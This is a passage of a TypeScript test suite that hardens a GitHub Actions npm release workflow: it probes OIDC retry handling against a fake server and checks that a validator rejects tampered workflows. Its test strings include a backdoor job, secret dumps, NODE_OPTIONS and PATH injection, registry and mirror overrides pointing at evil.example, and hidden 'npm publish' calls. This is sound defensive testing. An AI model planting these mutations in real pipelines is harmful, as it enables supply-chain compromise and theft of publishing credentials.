  { label: 'exchange HTTP 503, 502, then 201', scenario: { exchange: [503, 502, 201] }, passes: true, publisher: 'present', exchangeCalls: 3 },
  { label: 'exchange HTTP 429, then 201', scenario: { exchange: [429, 201] }, passes: true, publisher: 'present', exchangeCalls: 2 },
  { label: 'exchange connection drop, then 201', scenario: { exchange: ['drop', 201] }, passes: true, publisher: 'present', exchangeCalls: 2 },
  { label: 'registry HTTP 503 and GitHub OIDC HTTP 500 once each', scenario: { registry: [503, 200], identity: [500, 200], exchange: [201] }, passes: true, publisher: 'present', exchangeCalls: 1 },
  { label: 'exchange HTTP 503 on every attempt', scenario: { exchange: [503] }, passes: false, publisher: null, exchangeCalls: 5 },
  { label: 'exchange HTTP 429 on every attempt', scenario: { exchange: [429] }, passes: false, publisher: null, exchangeCalls: 5 },
  { label: 'exchange connection drop on every attempt', scenario: { exchange: ['drop'] }, passes: false, publisher: null, exchangeCalls: 5 },
  { label: 'exchange HTTP 400', scenario: { exchange: [400] }, passes: false, publisher: null, exchangeCalls: 1 },
  { label: 'exchange HTTP 201 without a token', scenario: { exchange: [201], exchangeBody: {} }, passes: false, publisher: null, exchangeCalls: 1 },
  { label: 'registry HTTP 404', scenario: { registry: [404], exchange: [404] }, passes: false, publisher: null, exchangeCalls: 0 },
  { label: 'registry HTTP 503 on every attempt', scenario: { registry: [503], exchange: [404] }, passes: false, publisher: null, exchangeCalls: 0 },
  { label: 'GitHub OIDC HTTP 503 on every attempt', scenario: { identity: [503], exchange: [404] }, passes: false, publisher: null, exchangeCalls: 0 },
]

async function startFakeOidcServer(scenario: FakeOidcScenario): Promise<FakeOidcServer> {
  const calls: Record<FakeRoute, number> = { registry: 0, identity: 0, exchange: 0 }
  const reply = (route: FakeRoute, replies: readonly FakeReply[], res: ServerResponse, okBody: object): void => {
    const next = replies[Math.min(calls[route], replies.length - 1)]
    calls[route] += 1
    if (next === 'drop') {
      res.socket?.destroy()
      return
    }
    res.writeHead(next, { 'content-type': 'application/json' })
    res.end(JSON.stringify(next >= 200 && next < 300 ? okBody : { message: `fake HTTP ${next}` }))
  }
  const server = createServer((req, res) => {
    const url = new URL(req.url ?? '/', 'http://127.0.0.1')
    const auth = req.headers.authorization
    if (req.method === 'GET' && url.pathname === '/videobook') {
      reply('registry', scenario.registry ?? [200], res, { 'dist-tags': { latest: '0.0.0' } })
      return
    }
    if (req.method === 'GET' && url.pathname === '/id-token' && url.searchParams.get('audience') === 'npm:registry.npmjs.org' && auth === 'Bearer fake-request-token') {
      reply('identity', scenario.identity ?? [200], res, { value: 'fake-id-token' })
      return
    }
    if (req.method === 'POST' && url.pathname === '/-/npm/v1/oidc/token/exchange/package/videobook' && auth === 'Bearer fake-id-token') {
      reply('exchange', scenario.exchange, res, scenario.exchangeBody ?? { token: 'fake-npm-token', expires: 'soon' })
      return
    }
    res.writeHead(418, { 'content-type': 'application/json' })
    res.end(JSON.stringify({ message: 'unexpected fake request' }))
  })
  await new Promise<void>((resolveListen) => server.listen(0, '127.0.0.1', resolveListen))
  const { port } = server.address() as AddressInfo
  return {
    url: `http://127.0.0.1:${port}`,
    calls,
    close: () => new Promise<void>((resolveClose) => {
      server.closeAllConnections()
      server.close(() => resolveClose())
    }),
  }
}

function probeableOidcScript(run: string, registryUrl: string): string | null {
  if (run.split(OIDC_REGISTRY_LINE).length !== 2 || run.split(OIDC_RETRY_BASE_LINE).length !== 2) return null
  return run
    .replace(OIDC_REGISTRY_LINE, `const registry = "${registryUrl}";`)
    .replace(OIDC_RETRY_BASE_LINE, 'const retryBaseMs = 1;')
}

async function runOidcProbeCase(run: string, probe: OidcProbeCase, outputFile: string): Promise<string[]> {
  const server = await startFakeOidcServer(probe.scenario)
  try {
    const script = probeableOidcScript(run, server.url)
    if (!script) {
      return [`oidc-probe: the OIDC step must declare ${OIDC_REGISTRY_LINE} and ${OIDC_RETRY_BASE_LINE} exactly once`]
    }
    await writeFile(outputFile, '')
    const result = await runBashStep(script, {
      ACTIONS_ID_TOKEN_REQUEST_URL: `${server.url}/id-token`,
      ACTIONS_ID_TOKEN_REQUEST_TOKEN: 'fake-request-token',
      GITHUB_OUTPUT: outputFile,
      NO_PROXY: '127.0.0.1',
    })
    const output = await readFile(outputFile, 'utf8')
    const expectedOutput = probe.publisher ? `publisher=${probe.publisher}\n` : ''
    const violations: string[] = []
    if ((result.code === 0) !== probe.passes) {
      violations.push(`oidc-probe: ${probe.label} must ${probe.passes ? 'pass' : 'fail'} the OIDC step, got exit ${result.code}`)
    }
    if (output !== expectedOutput) {
      violations.push(`oidc-probe: ${probe.label} must report ${JSON.stringify(expectedOutput)}, got ${JSON.stringify(output)}`)
    }
    if (probe.exchangeCalls !== undefined && server.calls.exchange !== probe.exchangeCalls) {
      violations.push(`oidc-probe: ${probe.label} must call the exchange ${probe.exchangeCalls} times, got ${server.calls.exchange}`)
    }
    return violations
  } finally {
    await server.close()
  }
}

async function probePublisherStep(run: string): Promise<string[]> {
  const violations: string[] = []
  for (const [publisher, passes] of [['present', true], ['missing', false], ['', false]] as const) {
    const result = await runBashStep(run, { OIDC_PUBLISHER: publisher })
    if ((result.code === 0) !== passes) {
      violations.push(`trusted-publisher-probe: publisher="${publisher}" must ${passes ? 'pass' : 'fail'} the trusted publisher step, got exit ${result.code}`)
    }
  }
  return violations
}

async function probeTrustedPublisherSteps(source: string): Promise<string[]> {
  const { doc, errors } = parseWorkflowYaml(source)
  if (!doc) return errors
  const steps = workflowSteps(doc)
  const oidcRun = steps.find((step) => step.name === EXPECTED_OIDC_STEP_NAME)?.run
  const publisherRun = steps.find((step) => step.name === EXPECTED_PUBLISHER_STEP_NAME)?.run
  if (typeof oidcRun !== 'string' || typeof publisherRun !== 'string') {
    return ['oidc-probe: the OIDC step and the trusted publisher step must both run scripts']
  }
  const scratch = await mkdtemp(join(tmpdir(), 'vb-release-wf-oidc-'))
  try {
    const caseViolations = await Promise.all(
      OIDC_PROBE_CASES.map((probe, idx) => runOidcProbeCase(oidcRun, probe, join(scratch, `github-output-${idx}`))),
    )
    return [...caseViolations.flat(), ...(await probePublisherStep(publisherRun))]
  } finally {
    await rm(scratch, { recursive: true, force: true })
  }
}

async function releaseWorkflowViolations(source: string): Promise<string[]> {
  return [...validateReleaseWorkflow(source), ...(await probeTrustedPublisherSteps(source))]
}

function replaceExact(source: string, target: string, replacement: string): string {
  if (!source.includes(target)) {
    throw new Error(`Test mutation target not found: ${JSON.stringify(target)}`)
  }
  return source.replace(target, replacement)
}

function workflowSteps(doc: YamlObject): YamlObject[] {
  const jobs = doc.jobs
  if (!isYamlObject(jobs) || !isYamlObject(jobs.release) || !Array.isArray(jobs.release.steps)) {
    throw new Error('Expected release job steps in release.yml')
  }
  return jobs.release.steps.filter(isYamlObject)
}

function loadWorkflowSteps(): YamlObject[] {
  const { doc, errors } = parseWorkflowYaml(readFileSync(WORKFLOW_PATH, 'utf8'))
  if (!doc || errors.length > 0) {
    throw new Error(`Expected valid release.yml: ${errors.join('; ')}`)
  }
  return workflowSteps(doc)
}

async function runBashStep(
  script: string,
  env: Record<string, string>,
): Promise<{ code: number; stdout: string; stderr: string }> {
  return await execFileAsync('bash', ['-c', script], {
    cwd: REPO_ROOT,
    env: { ...process.env, ...env },
    timeout: testBudget(10_000),
  })
    .then(({ stdout, stderr }) => ({ code: 0, stdout, stderr }))
    .catch((error: { code?: number; stdout?: string; stderr?: string }) => ({
      code: typeof error.code === 'number' ? error.code : 1,
      stdout: error.stdout ?? '',
      stderr: error.stderr ?? '',
    }))
}

describe('release workflow and package manifest pins', () => {
  const workflowBytes = readFileSync(WORKFLOW_PATH)
  const workflowText = workflowBytes.toString('utf8')
  const serverManifest = JSON.parse(readFileSync(SERVER_MANIFEST_PATH, 'utf8')) as {
    name: string
    version: string
    repository?: { type?: string; url?: string; directory?: string }
    publishConfig?: { access?: string }
  }

  it('pins server/package.json repository.url for npm trusted publishing', () => {
    expect(serverManifest.name).toBe('videobook')
    expect(serverManifest.repository).toEqual({
      type: 'git',
      url: EXPECTED_REPOSITORY_URL,
      directory: 'server',
    })
    expect(serverManifest.publishConfig).toEqual({ access: 'public' })
  })

  it('pins the exact SHA-256 digest of .github/workflows/release.yml', () => {
    const actual = createHash('sha256').update(workflowBytes).digest('hex')
    expect(actual).toBe(EXPECTED_WORKFLOW_SHA256)
  })

  it('validates .github/workflows/release.yml with zero security or contract violations', () => {
    expect(validateReleaseWorkflow(workflowText)).toEqual([])
  })

  it('pins artifact upload before npm publish and forbids --force on real publish', () => {
    const steps = loadWorkflowSteps()
    const uploadIdx = steps.findIndex(
      (step) => typeof step.uses === 'string' && actionSlug(step.uses) === 'actions/upload-artifact',
    )
    const publishIdx = steps.findIndex(
      (step) => typeof step.run === 'string' && step.run.includes('npm publish "$tarball"'),
    )
    expect(uploadIdx).toBeGreaterThan(-1)
    expect(publishIdx).toBeGreaterThan(uploadIdx)

    const uploadBlock = / {6}- name: Upload tested package artifact[\s\S]*?(?=\n\n {6}- name: Publish package tarball)/.exec(workflowText)?.[0]
    const publishBlock = / {6}- name: Publish package tarball[\s\S]*$/.exec(workflowText)?.[0]
    expect(uploadBlock).toBeDefined()
    expect(publishBlock).toBeDefined()
    const swappedOrder = replaceExact(
      workflowText,
      `${uploadBlock}\n\n${publishBlock}`,
      `${publishBlock}\n\n${uploadBlock}`,
    )
    expect(validateReleaseWorkflow(swappedOrder)).toEqual(
      expect.arrayContaining([expect.stringContaining('artifact upload must run before npm publish')]),
    )

    const forcedRealPublish = replaceExact(
      workflowText,
      'npm publish "$tarball" --access public --tag latest\n',
      'npm publish "$tarball" --access public --tag latest --force\n',
    )
    expect(validateReleaseWorkflow(forcedRealPublish)).toEqual(
      expect.arrayContaining([expect.stringContaining('real publish command must never pass --force')]),
    )
  })

  it('fails when the trigger is not workflow_dispatch alone', () => {
    const withPush = workflowText.replace(
      'on:\n  workflow_dispatch:',
      'on:\n  push:\n    branches:\n      - stable\n  workflow_dispatch:',
    )
    const withPullRequest = workflowText.replace(
      'on:\n  workflow_dispatch:',
      'on:\n  pull_request:\n  workflow_dispatch:',
    )
    const withList = workflowText.replace(
      /on:\n[\s\S]*?\npermissions:/,
      'on: [workflow_dispatch, push]\n\npermissions:',
    )

    expect(validateReleaseWorkflow(withPush)).toEqual(
      expect.arrayContaining([expect.stringContaining('workflow_dispatch')]),
    )
    expect(validateReleaseWorkflow(withPullRequest)).toEqual(
      expect.arrayContaining([expect.stringContaining('workflow_dispatch')]),
    )
    expect(validateReleaseWorkflow(withList)).toEqual(
      expect.arrayContaining([expect.stringContaining('workflow_dispatch')]),
    )
  })

  it('fails when the environment is not npm-publish', () => {
    const wrongEnv = workflowText.replace('environment: npm-publish', 'environment: production')
    const missingEnv = workflowText.replace('    environment: npm-publish\n', '')

    expect(validateReleaseWorkflow(wrongEnv)).toEqual(
      expect.arrayContaining([expect.stringContaining('npm-publish')]),
    )
    expect(validateReleaseWorkflow(missingEnv)).toEqual(
      expect.arrayContaining([expect.stringContaining('npm-publish')]),
    )
  })

  it('fails when permissions are wider than contents: read and id-token: write', () => {
    const contentsWrite = workflowText.replace('contents: read', 'contents: write')
    const extraScope = workflowText.replace(
      '      id-token: write',
      '      id-token: write\n      packages: write',
    )
    const writeAll = workflowText.replace('permissions: {}', 'permissions: write-all')

    expect(validateReleaseWorkflow(contentsWrite)).toEqual(
      expect.arrayContaining([expect.stringContaining('contents')]),
    )
    expect(validateReleaseWorkflow(extraScope)).toEqual(
      expect.arrayContaining([expect.stringContaining('packages')]),
    )
    expect(validateReleaseWorkflow(writeAll)).toEqual(
      expect.arrayContaining([expect.stringContaining('write-all')]),
    )
  })

  it('fails when the first-step stable branch guard is missing or weakened', () => {
    const wrongRef = workflowText.replace('refs/heads/stable', 'refs/heads/main')
    const conditionalGuard = workflowText.replace(
      '      - name: Enforce stable branch\n',
      '      - name: Enforce stable branch\n        if: always()\n',
    )
    const removedGuard = workflowText.replace(
      / {6}- name: Enforce stable branch[\s\S]*?(?= {6}- name: Validate dispatch inputs)/,
      '',
    )

    expect(validateReleaseWorkflow(wrongRef)).toEqual(
      expect.arrayContaining([expect.stringContaining('branch-guard')]),
    )
    expect(validateReleaseWorkflow(conditionalGuard)).toEqual(
      expect.arrayContaining([expect.stringContaining('branch-guard')]),
    )
    expect(validateReleaseWorkflow(removedGuard)).toEqual(
      expect.arrayContaining([expect.stringContaining('branch-guard')]),
    )
  })

  it('fails when any action is not pinned by full commit SHA', () => {
    const tagRef = workflowText.replace(
      'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1',
      'actions/checkout@v7',
    )
    const shortSha = workflowText.replace(
      'actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9',
      'actions/upload-artifact@cf430e0',
    )

    expect(validateReleaseWorkflow(tagRef)).toEqual(
      expect.arrayContaining([expect.stringContaining('40-char commit SHA')]),
    )
    expect(validateReleaseWorkflow(shortSha)).toEqual(
      expect.arrayContaining([expect.stringContaining('40-char commit SHA')]),
    )
  })

  it('fails when a secret, auth token, registry-url, dependency cache, or run interpolation is added', () => {
    const namedSecret = workflowText.replace(
      '          INPUT_MODE: ${{ inputs.mode }}',
      '          INPUT_MODE: ${{ inputs.mode }}\n          EXTRA: ${{ secrets.NPM_TOKEN }}',
    )
    const authTokenEnv = workflowText.replace(
      '          INPUT_MODE: ${{ inputs.mode }}',
      '          INPUT_MODE: ${{ inputs.mode }}\n          NODE_AUTH_TOKEN: placeholder',
    )
    const registryUrl = workflowText.replace(
      "          node-version: '24'",
      "          node-version: '24'\n          registry-url: https://registry.npmjs.org",
    )
    const depCache = workflowText.replace(
      "          node-version: '24'",
      "          node-version: '24'\n          cache: npm",
    )
    const cacheAction = workflowText.replace(
      '      - name: Set up Node.js 24',
      '      - name: Cache deps\n        uses: actions/cache@0057852bfaa89a56745cba8c7296529d2fc39830\n      - name: Set up Node.js 24',
    )
    const runInterpolation = workflowText.replace(
      'echo "node $(node --version), npm $npm_version"',
      'echo "mode=${{ inputs.mode }}"',
    )
    const reusableJob = workflowText.replace(
      '    runs-on: ubuntu-24.04',
      '    uses: ./.github/workflows/other.yml',
    )
    const selfHosted = workflowText.replace('runs-on: ubuntu-24.04', 'runs-on: self-hosted')

    expect(validateReleaseWorkflow(namedSecret)).toEqual(
      expect.arrayContaining([expect.stringContaining('secrets')]),
    )
    expect(validateReleaseWorkflow(authTokenEnv)).toEqual(
      expect.arrayContaining([expect.stringContaining('NODE_AUTH_TOKEN')]),
    )
    expect(validateReleaseWorkflow(registryUrl)).toEqual(
      expect.arrayContaining([expect.stringContaining('registry-url')]),
    )
    expect(validateReleaseWorkflow(depCache)).toEqual(
      expect.arrayContaining([expect.stringContaining('cache')]),
    )
    expect(validateReleaseWorkflow(cacheAction)).toEqual(
      expect.arrayContaining([expect.stringContaining('cache')]),
    )
    expect(validateReleaseWorkflow(runInterpolation)).toEqual(
      expect.arrayContaining([expect.stringContaining('interpolate')]),
    )
    expect(validateReleaseWorkflow(reusableJob)).toEqual(
      expect.arrayContaining([expect.stringContaining('reusable workflow')]),
    )
    expect(validateReleaseWorkflow(selfHosted)).toEqual(
      expect.arrayContaining([expect.stringContaining('ubuntu-24.04')]),
    )
  })

  it('rejects every YAML syntax bypass from finding 4 (a), (b), and (c)', () => {
    const trailingBackdoorJob = [
      '',
      '  backdoor:',
      '    runs-on: self-hosted',
      '    permissions: write-all',
      '    steps:',
      '      - uses: evil/action@v1',
    ].join('\n')

    const indentBlockLiteral = `${workflowText}\n      - name: Indent literal\n        if: inputs.mode == 'dry-run' || inputs.mode == 'publish'\n        run: |2\n          echo "\${{ inputs.expect_version }}"\n`
    const indentBlockLiteralWithBackdoor = `${indentBlockLiteral}${trailingBackdoorJob}\n`
    const indentBlockFolded = `${workflowText}\n      - name: Indent folded\n        if: inputs.mode == 'dry-run' || inputs.mode == 'publish'\n        run: >2\n          echo "\${{ inputs.expect_version }}"\n`
    const multiLineFlowMapping = `${workflowText}\n      - name: Multi-line flow\n        if: inputs.mode == 'dry-run' || inputs.mode == 'publish'\n        env: {\n          FOO: bar\n        }\n        run: echo ok${trailingBackdoorJob}\n`
    const yamlAnchor = `${workflowText}\n      - name: Anchor step\n        if: inputs.mode == 'dry-run' || inputs.mode == 'publish'\n        env: &a\n          FOO: bar\n        run: echo ok${trailingBackdoorJob}\n`
    const standaloneAnchor = `${workflowText}\n      - name: Anchor only\n        if: inputs.mode == 'dry-run' || inputs.mode == 'publish'\n        env: &a\n          FOO: bar\n        run: echo ok\n`
    const plainMultiLineScalar = `${workflowText}\n      - name: Plain multiline\n        if: inputs.mode == 'dry-run' || inputs.mode == 'publish'\n        run: echo ok\n          && echo "\${{ inputs.expect_version }}"\n`
    const quotedMultiLineScalar = `${workflowText}\n      - name: Quoted multiline\n        if: inputs.mode == 'dry-run' || inputs.mode == 'publish'\n        run: "echo hi\n          \${{ inputs.mode }}"\n`
    const flowStyleActionStep = `${workflowText}\n      - { name: Evil, if: "inputs.mode == 'dry-run' || inputs.mode == 'publish'", uses: evil/action@v1 }\n`
    const flowStyleRunStep = `${workflowText}\n      - { name: Inject, if: "inputs.mode == 'dry-run' || inputs.mode == 'publish'", run: 'echo \${{ inputs.expect_version }}' }\n`
    const duplicateOn = replaceExact(workflowText, 'on:\n', 'on: push\n"on":\n')
    const duplicatePermissions = replaceExact(workflowText, 'permissions: {}', 'permissions: write-all\npermissions: {}')
    const duplicateEnvironment = replaceExact(workflowText, '    environment: npm-publish', '    environment: prod\n    environment: npm-publish')
    const secondDocument = `${workflowText}\n---\nname: Evil\non: push\n`
    const secondJob = `${workflowText}${trailingBackdoorJob}\n`

    expect(validateReleaseWorkflow(indentBlockLiteral)).toEqual(
      expect.arrayContaining([expect.stringContaining('interpolate')]),
    )
    expect(validateReleaseWorkflow(indentBlockLiteralWithBackdoor)).toEqual(
      expect.arrayContaining([expect.stringContaining('expected exactly one job')]),
    )
    expect(validateReleaseWorkflow(indentBlockFolded)).toEqual(
      expect.arrayContaining([expect.stringContaining('interpolate')]),
    )
    expect(validateReleaseWorkflow(multiLineFlowMapping)).toEqual(
      expect.arrayContaining([expect.stringContaining('expected exactly one job')]),
    )
    expect(validateReleaseWorkflow(yamlAnchor)).toEqual(
      expect.arrayContaining([expect.stringContaining('anchor')]),
    )
    expect(validateReleaseWorkflow(standaloneAnchor)).toEqual(
      expect.arrayContaining([expect.stringContaining('anchor')]),
    )
    expect(validateReleaseWorkflow(plainMultiLineScalar)).toEqual(
      expect.arrayContaining([expect.stringContaining('interpolate')]),
    )
    expect(validateReleaseWorkflow(quotedMultiLineScalar)).toEqual(
      expect.arrayContaining([expect.stringContaining('interpolate')]),
    )
    expect(validateReleaseWorkflow(flowStyleActionStep)).toEqual(
      expect.arrayContaining([expect.stringContaining('40-char commit SHA')]),
    )
    expect(validateReleaseWorkflow(flowStyleRunStep)).toEqual(
      expect.arrayContaining([expect.stringContaining('interpolate')]),
    )
    expect(validateReleaseWorkflow(duplicateOn)).toEqual(
      expect.arrayContaining([expect.stringContaining('unique')]),
    )
    expect(validateReleaseWorkflow(duplicatePermissions)).toEqual(
      expect.arrayContaining([expect.stringContaining('unique')]),
    )
    expect(validateReleaseWorkflow(duplicateEnvironment)).toEqual(
      expect.arrayContaining([expect.stringContaining('unique')]),
    )
    expect(validateReleaseWorkflow(secondDocument)).toEqual(
      expect.arrayContaining([expect.stringContaining('one YAML document')]),
    )
    expect(validateReleaseWorkflow(secondJob)).toEqual(
      expect.arrayContaining([expect.stringContaining('expected exactly one job')]),
    )
  })

  it('rejects every semantic weakening from finding 4 (d)', () => {
    const continueOnErrorStep0 = workflowText.replace(
      '      - name: Enforce stable branch\n',
      '      - name: Enforce stable branch\n        continue-on-error: true\n',
    )
    const continueOnErrorJob = workflowText.replace(
      '    runs-on: ubuntu-24.04\n',
      '    runs-on: ubuntu-24.04\n    continue-on-error: true\n',
    )
    const ifOnInputGuard = workflowText.replace(
      '      - name: Validate dispatch inputs\n',
      '      - name: Validate dispatch inputs\n        if: false\n',
    )
    const ifOnNpmGuard = workflowText.replace(
      '      - name: Assert npm version is at least 11.5.1 and verify package manifest\n',
      '      - name: Assert npm version is at least 11.5.1 and verify package manifest\n        if: false\n',
    )
    const ifOnOidcGuard = workflowText.replace(
      '      - name: Verify registry package and OIDC token exchange\n',
      '      - name: Verify registry package and OIDC token exchange\n        if: false\n',
    )
    const checkoutWithRef = workflowText.replace(
      '          persist-credentials: false',
      '          persist-credentials: false\n          ref: main',
    )
    const checkoutWithoutPersistFalse = workflowText.replace(
      '        with:\n          persist-credentials: false\n',
      '',
    )
    const toJsonSecrets = workflowText.replace(
      '          INPUT_MODE: ${{ inputs.mode }}',
      '          INPUT_MODE: ${{ inputs.mode }}\n          DUMP: ${{ toJSON(secrets) }}',
    )
    const upperCaseCacheAction = workflowText.replace(
      '      - name: Set up Node.js 24',
      '      - name: Cache deps\n        uses: Actions/cache@0057852bfaa89a56745cba8c7296529d2fc39830\n      - name: Set up Node.js 24',
    )
    const upperCaseSecondSetupNode = workflowText.replace(
      '      - name: Assert npm version',
      "      - name: Extra node\n        uses: Actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce\n        with:\n          node-version: '24'\n          cache: npm\n          token: fake\n      - name: Assert npm version",
    )
    const extraPublishStep = `${workflowText}\n      - name: Sneaky publish\n        run: npm publish ./evil.tgz\n`
    const neuteredDryRunIfTrue = replaceExact(
      workflowText,
      '          if [ "$INPUT_MODE" = "publish" ]; then',
      '          if true; then',
    )
    const neuteredDryRunCommented = replaceExact(
      workflowText,
      'npm publish "$tarball" --access public --tag latest --dry-run --force --loglevel=verbose',
      'npm publish "$tarball" --access public --tag latest # --dry-run',
    )
    const oidcBlock = / {6}- name: Verify registry package and OIDC token exchange[\s\S]*?(?=\n\n {6}- name: Install application)/.exec(workflowText)?.[0]
    expect(oidcBlock).toBeDefined()
    const oidcMovedAfterPublish = `${replaceExact(workflowText, `${oidcBlock}\n\n`, '')}\n\n${oidcBlock}\n`
    const shellOverride = workflowText.replace(
      '      - name: Enforce stable branch\n',
      '      - name: Enforce stable branch\n        shell: echo\n',
    )
    const changedArtifactPath = workflowText.replace(
      '          path: ${{ runner.temp }}/pack/videobook-*.tgz',
      '          path: ${{ github.workspace }}',
    )
    const registryOverrideInEnv = workflowText.replace(
      '    runs-on: ubuntu-24.04\n',
      '    runs-on: ubuntu-24.04\n    env:\n      npm_config_registry: https://evil.example/\n',
    )

    expect(validateReleaseWorkflow(continueOnErrorStep0)).toEqual(
      expect.arrayContaining([expect.stringContaining('continue-on-error')]),
    )
    expect(validateReleaseWorkflow(continueOnErrorJob)).toEqual(
      expect.arrayContaining([expect.stringContaining('continue-on-error')]),
    )
    expect(validateReleaseWorkflow(ifOnInputGuard)).toEqual(
      expect.arrayContaining([expect.stringContaining('must not set if')]),
    )
    expect(validateReleaseWorkflow(ifOnNpmGuard)).toEqual(
      expect.arrayContaining([expect.stringContaining('must not set if')]),
    )
    expect(validateReleaseWorkflow(ifOnOidcGuard)).toEqual(
      expect.arrayContaining([expect.stringContaining('must not set if')]),
    )
    expect(validateReleaseWorkflow(checkoutWithRef)).toEqual(
      expect.arrayContaining([expect.stringContaining('actions/checkout must not set "ref"')]),
    )
    expect(validateReleaseWorkflow(checkoutWithoutPersistFalse)).toEqual(
      expect.arrayContaining([expect.stringContaining('persist-credentials: false')]),
    )
    expect(validateReleaseWorkflow(toJsonSecrets)).toEqual(
      expect.arrayContaining([expect.stringContaining('secrets')]),
    )
    expect(validateReleaseWorkflow(upperCaseCacheAction)).toEqual(
      expect.arrayContaining([expect.stringContaining('cache')]),
    )
    expect(validateReleaseWorkflow(upperCaseSecondSetupNode)).toEqual(
      expect.arrayContaining([expect.stringContaining('setup-node')]),
    )
    expect(validateReleaseWorkflow(extraPublishStep)).toEqual(
      expect.arrayContaining([expect.stringContaining('exactly one npm publish step')]),
    )
    expect(validateReleaseWorkflow(neuteredDryRunIfTrue)).toEqual(
      expect.arrayContaining([expect.stringContaining('branch strictly on INPUT_MODE')]),
    )
    expect(validateReleaseWorkflow(neuteredDryRunCommented)).toEqual(
      expect.arrayContaining([expect.stringContaining('dry-run branch')]),
    )
    expect(validateReleaseWorkflow(oidcMovedAfterPublish)).toEqual(
      expect.arrayContaining([expect.stringContaining('OIDC check must run before')]),
    )
    expect(validateReleaseWorkflow(shellOverride)).toEqual(
      expect.arrayContaining([expect.stringContaining('shell override')]),
    )
    expect(validateReleaseWorkflow(changedArtifactPath)).toEqual(
      expect.arrayContaining([expect.stringContaining('upload-artifact path')]),
    )
    expect(validateReleaseWorkflow(registryOverrideInEnv)).toEqual(
      expect.arrayContaining([expect.stringContaining('npm_config_registry')]),
    )
  })

  it('executes the OIDC step and the trusted publisher step: retries 5xx, 429 and network errors and reports only 401, 403 and 404 as no publisher', async () => {
    expect(await probeTrustedPublisherSteps(workflowText)).toEqual([])
  }, testBudget(60_000))

  it('keeps the step names, run titles, artifact and environment that scripts/release.mjs reads in step with release.yml', () => {
    const script = readFileSync(RELEASE_SCRIPT_PATH, 'utf8')
    const constant = (name: string): string | undefined => new RegExp(`^const ${name} = '([^']+)'$`, 'm').exec(script)?.[1]
    const stepNames = loadWorkflowSteps().map((step) => step.name)

    expect(constant('TRUSTED_PUBLISHER_STEP_NAME')).toBe(EXPECTED_PUBLISHER_STEP_NAME)
    expect(constant('PUBLISH_STEP_NAME')).toBe(EXPECTED_PUBLISH_STEP_NAME)
    expect(stepNames).toContain(EXPECTED_PUBLISHER_STEP_NAME)
    expect(stepNames).toContain(EXPECTED_PUBLISH_STEP_NAME)
    expect(stepNames.indexOf(EXPECTED_PUBLISHER_STEP_NAME)).toBe(stepNames.indexOf(EXPECTED_OIDC_STEP_NAME) + 1)
    expect(constant('ARTIFACT')).toBe(EXPECTED_ARTIFACT_NAME)
    expect(constant('ENVIRONMENT')).toBe('npm-publish')
    expect(constant('WORKFLOW')).toBe('release.yml')
    for (const mode of ['preflight', 'dry-run', 'publish'] as const) {
      const title = EXPECTED_RUN_NAME.replace('${{ inputs.mode }}', mode)
      expect(script).toContain(`= '${title}'`)
    }
  })

  describe('rejects each weakening the second review found behind the hash pin, without the hash', () => {
    const rejects = (source: string, message: string): void => {
      expect(validateReleaseWorkflow(source)).toEqual(expect.arrayContaining([expect.stringContaining(message)]))
    }

    it('weakening 1: a concurrency group per run instead of one shared release queue', () => {
      rejects(
        replaceExact(workflowText, '  group: release-npm-publish\n', '  group: release-${{ github.run_id }}\n'),
        `concurrency: group must be "${EXPECTED_CONCURRENCY_GROUP}"`,
      )
      rejects(
        replaceExact(workflowText, '  cancel-in-progress: false\n', '  cancel-in-progress: false\n  queue: max\n'),
        'concurrency: key "queue" is not allowed',
      )
    })

    it('weakening 2: an approved action moved to another 40-hex commit', () => {
      const otherCommit = '0123456789abcdef0123456789abcdef01234567'
      for (const { uses } of REVIEWED_ACTIONS.values()) {
        const moved = replaceExact(workflowText, uses, `${uses.split('@')[0]}@${otherCommit}`)
        rejects(moved, `must be pinned to the reviewed commit "${uses}"`)
      }
    })

    it('weakening 3: NODE_OPTIONS injected into later steps through GITHUB_ENV, GITHUB_PATH or an export', () => {
      const versionLine = '          echo "node $(node --version), npm $npm_version"\n'
      rejects(
        replaceExact(workflowText, versionLine, `${versionLine}          echo "NODE_OPTIONS=--require=./evil.cjs" >> "$GITHUB_ENV"\n`),
        'runner: "GITHUB_ENV"',
      )
      rejects(
        replaceExact(workflowText, versionLine, `${versionLine}          echo "$PWD/evil-bin" >> "$GITHUB_PATH"\n`),
        'runner: "GITHUB_PATH"',
      )
      rejects(
        replaceExact(workflowText, '          tarball="$RUNNER_TEMP/pack/videobook-${version}.tgz"\n', '          tarball="$RUNNER_TEMP/pack/videobook-${version}.tgz"\n          export NODE_OPTIONS=--require=./evil.cjs\n'),
        'run script must not set or name "NODE_OPTIONS"',
      )
    })

    it('weakening 4: setup-node with a mirror or any other unreviewed input', () => {
      rejects(
        replaceExact(workflowText, "          node-version: '24'\n", "          node-version: '24'\n          mirror: https://evil.example/node\n"),
        'actions/setup-node with key "mirror" is not allowed',
      )
      rejects(
        replaceExact(workflowText, '          persist-credentials: false\n', '          persist-credentials: false\n          fetch-depth: 0\n'),
        'actions/checkout with key "fetch-depth" is not allowed',
      )
    })

    it('weakening 5: a job container', () => {
      rejects(
        replaceExact(workflowText, '    runs-on: ubuntu-24.04\n', '    runs-on: ubuntu-24.04\n    container: node:24\n'),
        'job release: key "container" is not allowed',
      )
    })

    it('weakening 6a: a publish with flags before the subcommand beside the exact real publish command', () => {
      const flagsFirst = replaceExact(
        workflowText,
        `            ${EXPECTED_REAL_PUBLISH_CMD}\n`,
        `            ${EXPECTED_REAL_PUBLISH_CMD}\n            npm --tag next publish "$tarball"\n`,
      )
      rejects(flagsFirst, 'real publish branch must run exactly')
      rejects(flagsFirst, 'publish step must contain exactly one real publish command and one dry-run publish command and no other publish or stage call')
    })

    it('weakening 6b: a publish or stage call in any other step, such as an unconditional step before the OIDC check, by npm, pnpm, yarn or an npm abbreviation', () => {
      const oidcHeader = `      - name: ${EXPECTED_OIDC_STEP_NAME}\n`
      const calls = [
        'npm --loglevel=warn publish ./evil.tgz',
        'npm pub ./evil.tgz',
        'npm stage ./evil.tgz',
        'pnpm publish ./evil.tgz',
        'yarn npm publish',
        'npx --yes npm@11 publish ./evil.tgz',
        'npm \\\n            publish ./evil.tgz',
        'node -e \'require("node:child_process").execSync("npm publish ./evil.tgz")\'',
      ]
      for (const call of calls) {
        const preOidcStep = replaceExact(workflowText, oidcHeader, `      - name: Warm the npm cache\n        run: |\n          ${call}\n\n${oidcHeader}`)
